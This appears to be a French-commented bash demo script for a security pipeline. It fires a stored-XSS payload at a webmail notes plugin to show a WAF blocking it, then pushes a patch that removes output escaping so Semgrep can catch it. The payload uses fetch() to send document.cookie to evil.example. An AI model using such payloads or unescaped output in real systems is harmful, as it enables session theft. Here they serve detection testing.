#!/usr/bin/env bash
# S6 — XSS stockée dans une note : Semgrep la détecte dans le code (règle maison, analyse de flux),
# et le WAF (ModSecurity + OWASP CRS) bloque la charge utile en exécution.
#   scripts/demo/s6-xss.sh          # partie exécution (WAF) puis partie code (PR)
#   scripts/demo/s6-xss.sh waf      # partie exécution seulement
source "$(dirname "$0")/lib.sh"

title "S6 · XSS stockée dans une note"
step "1/2 Exécution : la charge utile est envoyée au webmail, le WAF la refuse"
payload='<script>fetch("https://evil.example/?c="+document.cookie)</script>'
for i in 1 2 3; do
    code=$(curl -s -o /dev/null -w '%{http_code}' --cacert "$CA" --resolve "$RESOLVE" \
        "$WEBMAIL/?_task=mail&_action=plugin.mail_notes.save" \
        --data-urlencode "_note=$payload" -d "_uid=$i" -d _mbox=INBOX)
    [[ "$code" == 403 ]] && ok "requête $i refusée par le WAF (HTTP 403)" || ko "requête $i : HTTP $code"
done
info "Grafana : $GRAFANA_URL/d/webmail-security → « Requêtes bloquées par le WAF », « Règles CRS » (941xxx = XSS)"
[[ "${1:-}" == waf ]] && exit 0
pause

step "2/2 Code : le développeur retire l'échappement de la note affichée"
new_branch s6-xss
run git apply scripts/demo/patches/s6-xss.patch
git --no-pager diff -U0 | grep -E '^[-+] ' || true
git add -A app/plugins/mail_notes
commit_with_hooks "mail_notes : affichage brut des notes" || commit_bypass "mail_notes : affichage brut des notes"
push_pr "S6 · Affichage brut des notes (démonstration XSS)" \
    "Scénario S6 (docs/demonstrations.md) : sortie non échappée. Attendu : Semgrep roundcube-xss-unescaped-output, merge bloqué."
watch_checks
back_to_branch
